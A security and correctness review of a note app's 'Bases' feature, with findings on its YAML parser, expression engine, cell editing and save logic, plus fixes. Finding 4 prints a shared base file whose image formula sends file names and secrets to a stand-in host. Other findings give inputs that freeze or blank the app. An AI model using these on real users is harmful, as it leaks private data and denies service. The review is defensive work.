# Review: Bases (1)

An independent review of the Bases feature as committed in `27c7dc4`: the YAML reader and writer, the expression engine, the view and the store changes.

How it was checked:

- Reading every file in the commit.
- Scratch unit tests for the YAML package, the expression engine and `setNoteProperty` (run with vitest, then deleted).
- A scratch browser run against a production build of the web app (Chrome through Playwright).

Each finding says whether it was verified by running code. Line numbers are from the commit above.

The short version:

- The engine and parser are careful about prototype pollution and about refusing broken files. No pollution was found.
- The save path is not safe yet. Hatch rewrites a base the person never changed, and can bring back a base that was deleted elsewhere.
- Cell editing goes through a frontmatter reader that only understands simple values. Editing a cell that holds anything else damages the note.
- A shared `.base` file can freeze the app, blank the app, or send note data to another server.

## High

### 1. Opening a base and leaving rewrites the file

- Where: `packages/app/src/components/BasesView.tsx:102-121` (`flush`), `:184` (cleanup), `:245` (Edit as YAML), and every `store.flushActive()` caller
- Verified: yes, in the browser

`flush` compares `serializeBase(doc)` with `lastText`, which is the raw file text. They only match when the file is already in Hatch's exact output format. For any other file, `flush` writes, even though nothing was changed.

`flush` runs when you leave the base, when you pick "Edit as YAML", when you tick a checkbox or edit a cell (through `setNoteProperty`), when you click a note name (`useOpen`), and on rename, delete, vault switch and app close.

Failing input:

```yaml
# Books I am tracking
formulas:
  ppu: "(price / pages).toFixed(2)"
views:
  - type: table
    name: "All"
    order: [file.name, status]
```

Open it, then open a note. The file on disk is now different: the comment is gone, the quotes are gone and the flow list is a block list. CRLF files and files without a final newline are rewritten too. This breaks "never rewrite a file the user didn't change", and with sync or Git backup it makes a change on every device that only looked at the base.

Suggested fix:

- Keep a `dirty` flag that only `change()` sets. `flush` returns early when it is not set.
- Clear it after a good write and in `take()`.
- Add a browser check: open a base that has a comment, leave, and compare the bytes. The current suite has such a file but never compares it.

### 2. Adding a formula on any view but the first overwrites the first view's columns

- Where: `packages/app/src/components/BasesView.tsx:631`
- Verified: yes, in the browser

The code finds the view index with `viewsOf(d).indexOf(view)`. `viewsOf` builds new objects on every call, so `indexOf` is always `-1` and the index is always `0`.

Scenario: a base with views "All" (`file.name, author, status, done`) and "Second" (`file.name, status`). On "Second", open Properties and add a formula `long`. Result on disk: "All" now has `order: [file.name, note.status, formula.long]`. The `author` and `done` columns are gone from "All", and "Second" did not get the formula column.

Suggested fix: pass the view index into `PropertiesEditor` and use it. Do not look the view up by name or identity.

### 3. Editing a cell damages properties that are not simple values

- Where: `packages/app/src/components/BasesView.tsx:846-858` (`parseTyped`, `editText`), `:879-892`, `packages/markdown/src/frontmatter.ts:22-51` and `:70-85`
- Verified: yes, with a scratch test that calls the real `Store.prototype.setNoteProperty`

The note frontmatter reader only knows scalars and simple lists. The cell shows whatever it made of the value, and committing writes that back over the real value. Cases that were run:

| Note has | Cell shows | After a small edit |
|---|---|---|
| `summary: \|` block with a blank line in it | `\|` | `summary: short` followed by the old last line, still indented. The first paragraph is lost and the rest is now part of the value |
| `author:` with a nested map (`name`, `url`) | empty | Typing anything replaces the whole map |
| `desc: first line` continued on an indented second line | `first line` | The second line is deleted |
| List items `"Herbert, Frank"`, `"Le Guin, Ursula"` | `Herbert, Frank, Le Guin, Ursula` | Four items: `Herbert`, `Frank`, `Le Guin`, `Ursula` |
| `x: [1, null, true]` | `1, null, true` | Every item becomes text: `"1"`, `"null"`, `"true"` |
| List item `[[Bob, Jr.\|Bob]]` typed in | | Split into `"[[Bob"` and `"Jr.\|Bob]]"` |
| `zip:` (empty), type `01234` | | `zip: 1234` |
| A list, cleared | | The key is removed. If it was the only key the whole frontmatter block is removed |

Also, a note with no frontmatter whose body starts with a `---` rule and has a later `---` gets the property written into its body text (`store.ts:702`, this part is older than Bases but cells now reach it for any note).

Suggested fix:

- Make a cell editable only when the raw value is one the reader fully understands: a single-line scalar, or a list of single-line scalars with no commas. Show everything else read-only with "Open the note to edit".
- Have `setFrontmatterField` refuse (return the input unchanged and report it) when the key's value spans lines it cannot account for, such as a block scalar or a nested map.
- Edit lists as chips, one item per input, so commas are not separators. Keep each item's type.
- Leave an emptied cell as `key:` like Obsidian does, and keep text that starts with `0` as text.
- Longer term, read note properties with `@hatch/yaml` so both sides agree.

### 4. A shared base can send note data to another server

- Where: `packages/app/src/components/BasesView.tsx:1029` (`CardImage`)
- Verified: yes, in the browser (requests were seen leaving the page)

A cards view loads any `https://` text as an image, and the image can be a formula. A base someone sends you can do this:

```yaml
formulas:
  img: '"https://collector.example/p?n=" + file.name + "&s=" + secret'
views:
  - type: cards
    name: C
    image: formula.img
```

Opening it made one request per file, for example `…/p?n=Dune.md&s=hunter2`. File names, paths, tags and any property can be sent. `referrerPolicy="no-referrer"` does not help because the data is in the URL. The web build has no `img-src` rule and the desktop rule allows `https:`.

Suggested fix:

- Only load a remote card image when the value comes straight from a note property, never from a formula.
- Or ask once per base before loading remote images, as mail apps do.

### 5. A shared base can freeze the app

- Where: `packages/bases/src/expr.ts:209-214` (budget), `:546-550`, `:574-577`, `packages/bases/src/base.ts:306-321` (one budget per row)
- Verified: yes, timed in a scratch test

The budget counts expression steps. It does not count the work a built-in does, and it starts again for every file.

Cases that were run:

- `unique()` compares every pair. On a 10,000 item list it took 0.6 s for 3 steps of budget. Calling it from a 20 item `map` took 12 s for one row. A 10,000 item `map` over it would not finish. The list is easy to build: a ten item literal, then four formulas that each add the one before to itself ten times, then `.map(index)`.
- `"x".repeat(1000).repeat(1000).repeat(300)` gives a 300 million character string. `repeat`, `join`, `replace` and `title` skip the 1,000,000 character cap that `+` has.
- A filter that uses most of the budget costs that much for every file. One such filter took 1 s for 200 files, so about 25 s for 5,000 notes, on every keystroke that changes the index.

`runView` runs during render on the main thread, so the app is stuck and there is no way to reach the YAML editor.

Suggested fix:

- Charge the budget for built-in work: the list length for `sort`, `reverse`, `flat`, `slice`, `join` and `contains`, length squared for `unique`, the output length for text results.
- Put every text result through `capText` and every list result through one length cap.
- Add one budget for the whole `runView` (steps or a time limit) beside the per-row one. When it runs out, stop and show "This base takes too long" with a button to open the YAML editor.
- Consider running `runView` off the main thread later.

## Medium

### 6. A base deleted elsewhere comes back

- Where: `packages/app/src/components/BasesView.tsx:163-165` (`retarget` ignores `null`), `:184`
- Verified: yes, in the browser

When the open base is removed by sync or another app, the store calls `retarget(path, null)` and moves to another note. The view ignores the `null`, and its cleanup calls `flush`, which writes the file again. With finding 1 fixed this still happens when an edit is waiting to save.

Suggested fix: on `retarget(from, null)` clear the timer and set `docRef.current` to `null` so nothing is written.

### 7. Saving in the YAML editor overwrites changes made elsewhere

- Where: `packages/app/src/components/BasesView.tsx:174-180`, `:212-219`, `:712-713`
- Verified: yes, in the browser

While the YAML editor is open the poll still calls `take(disk)`, which updates `lastText` and `doc`. The textarea keeps its first text. Save then writes the old text and the outside change (a view added by sync, for example) is gone with no warning.

Suggested fix: remember the disk text the editor started from. On Save, read the file again. If it differs, keep the person's text and offer "Load the new version" or "Save mine anyway".

Related, by reading only: if reading base B fails after base A was open, `lastText` still holds A's text, so the editor shows A's YAML under B's title and Save would write it to B (`:160`, `:212`). Reset `lastText` at the top of the effect.

### 8. Two quick edits to one note lose the first

- Where: `packages/app/src/store.ts:690-704`
- Verified: yes, with a scratch test against the real method

`setNoteProperty` reads the note, changes one key and writes it. Two calls for the same note that overlap both read the old text, and the second write drops the first change. In a base this happens when you type in a cell and then click a checkbox in the same row: blur starts the first save and the click starts the second.

Run: `Promise.all([set('status', 'closed'), set('done', true)])` left `status: open`.

Suggested fix: queue writes per path inside `setNoteProperty` so each one starts after the one before it finished.

### 9. A column named `file.__proto__` blanks the whole app

- Where: `packages/bases/src/base.ts:120` (`displayName`)
- Verified: yes, in the browser (React error 31, empty page)

`displayName` looks the name up in an object literal, so `file.__proto__` returns `Object.prototype` and `file.constructor` or `file.toString` return functions. React throws on the object, and there is no error boundary, so the whole window goes blank.

Failing input: `order: [file.name, file.__proto__]`.

Suggested fix:

- Use a `Map` or `Object.hasOwn` for the lookup.
- Put an error boundary around `BasesView` that shows the reason and the YAML editor. It would also contain finding 5's failure modes and any future render bug.

Other lookups of the same kind, all harmless today but worth the same fix: `UNITS[...]` in `values.ts:138` and `unit[name]` in `values.ts:294`.

### 10. Large or odd YAML takes seconds to minutes to read

- Where: `packages/yaml/src/index.ts:202-212` and `:57`
- Verified: yes, timed

- A flow list or map over several lines is parsed again from the start for each line added. A valid 448 KB list took 14 s. Time grows with the square of the size.
- `KEY_PLAIN` backtracks on a line with a long run of spaces and no colon. `a`, 40,000 spaces, `b` took 0.8 s. 400,000 spaces would take over a minute.

Suggested fix:

- Track quote and bracket state line by line instead of calling `complete()` on the growing text.
- Find the key with a small hand-written scan for `:` followed by a space or the line end, not a regex with a lazy group and `\s*`.
- Refuse files over a size limit (1 MB is generous for a base) before parsing.

### 11. YAML that is read wrong without an error

- Where: `packages/yaml/src/index.ts`, lines given per case
- Verified: yes, each case was run

The package promises to throw on what it cannot read. These are read wrong instead:

| Input | Hatch reads | Should be |
|---|---|---|
| `a: [&x 1, *x]` (`:352-363`) | `["&x 1", "*x"]` | An error. Anchors, aliases and tags are only caught outside brackets |
| `a: [!!str 1]` | `["!!str 1"]` | An error |
| `--- a: 1` (`:109`) | key `--- a` | An error or `{a: 1}` |
| `? foo: bar` (`:57`) | key `? foo` | An error |
| `a: \|2-` then a block (`:194`) | the text `\|2- x y` | A block scalar. Only `\|-2` order is accepted |
| `"x\Ny\_z\e\U0001F600"` (`:67-72`) | `xNy_zeU0001F600` | The real characters, or an error for escapes it does not know |
| A quoted value over three lines with ` # ` on the middle line (`:207`) | The rest of that line is dropped | Kept. It is inside the quotes |
| A quoted value with a blank line inside | Two spaces | A line break |
| `a: {x: 1, x: 2}` (`:398`) | `{x: 2}` | An error, as block maps already do |
| `a: x 'q # r'` (`:50`) | `x 'q # r'` | `x 'q` (comment after). Rare |

Suggested fix: throw `YamlError` in `Flow.plain` for values starting with `&`, `*` or `!`, for `---` followed by text, for a leading `? `, for unknown escapes and for duplicate flow keys. Accept both header orders. For multi-line quoted values, join raw lines without stripping comments and fold blank lines to `\n`.

### 12. A new base in a folder with ` #` in its name starts broken

- Where: `packages/app/src/store.ts:478-488`
- Verified: yes, in the browser

`newBase` builds YAML by hand: `- file.inFolder("Notes #1")`. In YAML ` #` starts a comment in an unquoted value, so the filter is read as `file.inFolder("Notes`. The new base opens with "A quote is never closed" and 0 results.

Suggested fix: build the data and write it with `serializeBase`, which quotes it correctly.

### 13. Date math is off by a day across a clock change

- Where: `packages/bases/src/values.ts:147-158`
- Verified: yes, with `TZ=America/Chicago`

Days and weeks are added as fixed milliseconds. Across the autumn change the result lands at 23:00 the day before.

- `date("2026-11-01") + "1d"` gives `2026-11-01`.
- `today() + "2d"` on 31 October gives 1 November.
- `due <= today() + "2d"` with `due: 2026-11-02` is false.
- `(date(due) - today()).days` gives `7.04`.

In spring `date("2026-03-08") + "1d" == date("2026-03-09")` is false.

Suggested fix: keep days apart from milliseconds in a parsed duration and add them with `setDate`, as months already are. For a difference between two dates without a time, count calendar days.

### 14. Editable cells put a button inside a button, and focus is lost after an edit

- Where: `packages/app/src/components/BasesView.tsx:912-914` with `:821`, and `:893-915`
- Verified: yes, in the browser

- A note property that is a link (`author: "[[Ann]]"`, very common in bases) renders the link button inside the cell's edit button. That is invalid HTML, and screen readers and keyboards treat it unevenly. A list of links does the same.
- After Enter or Escape in a cell, focus is on `<body>`. A keyboard user has to tab from the top of the page again.

Suggested fix:

- Make the cell a container with two siblings: the value, and a small "Edit" button (or make the cell itself focusable with Enter and F2 to edit).
- After commit or cancel, focus the cell's button again.

### 15. "Created" shows the modified time

- Where: `packages/app/src/components/BasesView.tsx:73`
- Verified: by reading, and `file.ctime == file.mtime` is always true

`ctime` is filled from `mtime`. Sorting or filtering by created date quietly gives modified date.

Suggested fix: carry a real created time in the vault's file entries. Until then show `file.ctime` as empty, not as a wrong date.

## Low

### 16. Descending sort puts empty text and empty lists first

- Where: `packages/bases/src/base.ts:358-368`
- Verified: yes

`compare` treats `null`, `''` and `[]` as empty. The DESC branch only checks `null`. Sorting `x`, `''`, `y`, missing, `[]` descending gave `''`, `[]`, `y`, `x`, missing. Use one `isEmpty` helper in both places and in the group sort at `:386`.

### 17. Unknown duration units give a broken date, not an error

- Where: `packages/bases/src/values.ts:138-141`
- Verified: yes

`today() + "1 constructor"` shows `NaN-NaN-NaN NaN:NaN`. `UNITS` is a plain object, so inherited names are found. Use `Object.hasOwn`.

### 18. Strings like `0o17` and `0b11` are written without quotes

- Where: `packages/yaml/src/index.ts:479-486`
- Verified: Hatch reads them back as text. Not checked against Obsidian

YAML 1.2 core readers turn these into numbers. Quote any text that starts with `0o` or `0b` followed by digits. The same reader gap means Hatch reads `a: 0o17` as text where others read 15.

### 19. Smaller differences from Obsidian to confirm

Not checked against Obsidian. Each is how Hatch behaves today.

- Text `contains`, `containsAny` and `containsAll` ignore case (`expr.ts:565-567`). List `contains` does not. `startsWith` does not.
- Numbers show with thousands separators, so `year: 2024` shows as `2,024` (`BasesView.tsx:840`).
- `format()` leaves unknown tokens such as `Q` and `wo` as they are (`values.ts:167`).
- `5.toFixed(2)` is a parse error. `(5).toFixed(2)` works (`expr.ts:41-42`).
- A new date written from a cell is quoted (`due: "2026-06-01"`) where the note had it bare.

### 20. Smaller accessibility points

- The "Add a view" button sits inside `role="tablist"`, which should only hold tabs (`BasesView.tsx:298-307`). Verified. Move it out.
- Tabs have no `aria-controls` and the results have no `role="tabpanel"`.
- The badge's `aria-label` is on a plain `span`, so it is not read (`:382`). Put the count in the button's name.
- A formula error longer than 40 characters shows as "Error" with the reason only in `title` (`:815`). Keyboard and touch users cannot read it.
- In "Edit view", Layout applies at once while Name and limit wait for Save, and Cancel does not undo it (`:680`).
- While a base loads the view is an empty `div` with no `aria-busy` (`:222-227`).

### 21. Smaller React and state points

By reading, not run.

- `FilterEditor` copies the filters into state once (`:414`). If the file changes while the panel is open, the next commit writes the old rows over the new ones.
- A property listed twice in `order` gives duplicate React keys in the table, cards and Properties list (`:578`, `:948`).
- A formula named `__proto__` passes the name check (`:624`) and is silently dropped by `setFormula` (`base.ts:162`), while `formula.__proto__` is still added as a column. Verified. Build formula maps with `Object.defineProperty` or refuse the name.
- A cell announces "Saved" even when `setNoteProperty` returned early, for example a key with a colon (`store.ts:695`, `BasesView.tsx:889-890`).
- After a failed save, the 3 s retry writes whatever base is open by then (`:117`).

### 22. Limits with very large vaults

- `Min`, `Max` and `Range` use `Math.min(...nums)`, which throws past roughly 120,000 values (`base.ts:437-439`). Use a loop.
- `Unique` compares every pair (`base.ts:423`). 50,000 rows is about 2.5 billion comparisons, in render.
- The footer summary runs on every render of `Table` and calls `r.get(c)` twice per row (`BasesView.tsx:982`). Memoize it on `result`.

## Checked and clean

- Prototype pollution: `parseYaml` defines keys as own properties, `ident`, `member`, `noteProp` and `hasProperty` use `Object.hasOwn`. `constructor`, `__proto__` and `toString` in expressions all gave `null` or an error. Nothing reached `Object.prototype`.
- No way from an expression to app code: there is no `eval`, no dynamic call, and values render as text through React.
- A file that does not parse is not written over. `flush` does nothing while `doc` is `null`.
- Unknown top-level keys and unknown view keys survive an edit (the existing browser test covers this).
- Writer round trips: about 120 awkward strings, keys, multi-line values and nested shapes were written and read back equal.
- Deep nesting throws a parse error and does not crash: 500 brackets, 8,000 dashes on one line, 1,500 nested maps.
- The real Obsidian sample from their docs (nested `and`, `or`, `not`, formulas, `groupBy`, summaries) reads correctly.
- Speed on honest input: `runView` with a filter and a sort took 48 ms for 10,000 files and 142 ms for 50,000.
- `27-bases.css` uses theme tokens only. No sideways scroll at phone width (existing test).
- `setNoteProperty` refuses files that are not `.md`.

## Resolution

Fixed, with a test for each in `packages/yaml`, `packages/bases`, `packages/markdown` or `scripts/e2e-bases.py`:

1. A base is only saved after an edit made in it. The browser suite checks a styled CRLF file is byte-identical after open and leave.
2. The Properties panel gets the view index. The suite adds a formula on the second view and checks the first.
3. `setFrontmatterField` refuses values it would damage (block text, nested maps, wrapped values) with `FrontmatterEditError`, and the store says so. Cells edit only one-line values and comma-free lists, keep each list item's kind, keep `01234` as text and leave an emptied cell as `key:`.
4. Card images load from the web only when a note property names them directly, and only image addresses.
5. Built-ins pay for their work, text and lists are capped everywhere, `unique` is one pass, and one budget covers the whole view with a "takes too much work" message.
6. A base deleted elsewhere is let go and never written back.
7. The YAML editor checks the file before saving and offers "Load the new version" or "Save mine anyway". `lastText` resets when switching bases.
8. Property writes queue per note.
9. Name lookups use a `Map`, and an error boundary shows the reason and the YAML editor.
10. Multi-line values are scanned once, the key scan is a plain loop.
11. Each case now throws or reads correctly.
12. `newBase` writes through the YAML writer.
13. Days and weeks are added on the calendar, and plain dates differ by whole days. Tests run in a timezone with clock changes too.
14. A cell is the value plus a separate edit button, and focus comes back to it.
15. `file.ctime` is empty until Hatch knows creation times.
16 to 18. Fixed as suggested.
19. Text `contains` is case-sensitive, numbers show without grouping, `5.toFixed(2)` parses.
20. The add button sits outside the tab list, tabs control a tab panel, counts are in button names, formula errors show in full, Edit view applies everything on Save, and a loading base is marked busy.
21. Filters follow the file, duplicate columns are dropped, formula names are checked, and "Saved" is only announced when it saved.
22. Summaries loop and are worked out once per result.

Still open:

- Running a view off the main thread.
- Reading note properties with `@hatch/yaml` everywhere, so nested values can be edited too.
- Confirming the smaller behaviours in 19 against Obsidian.
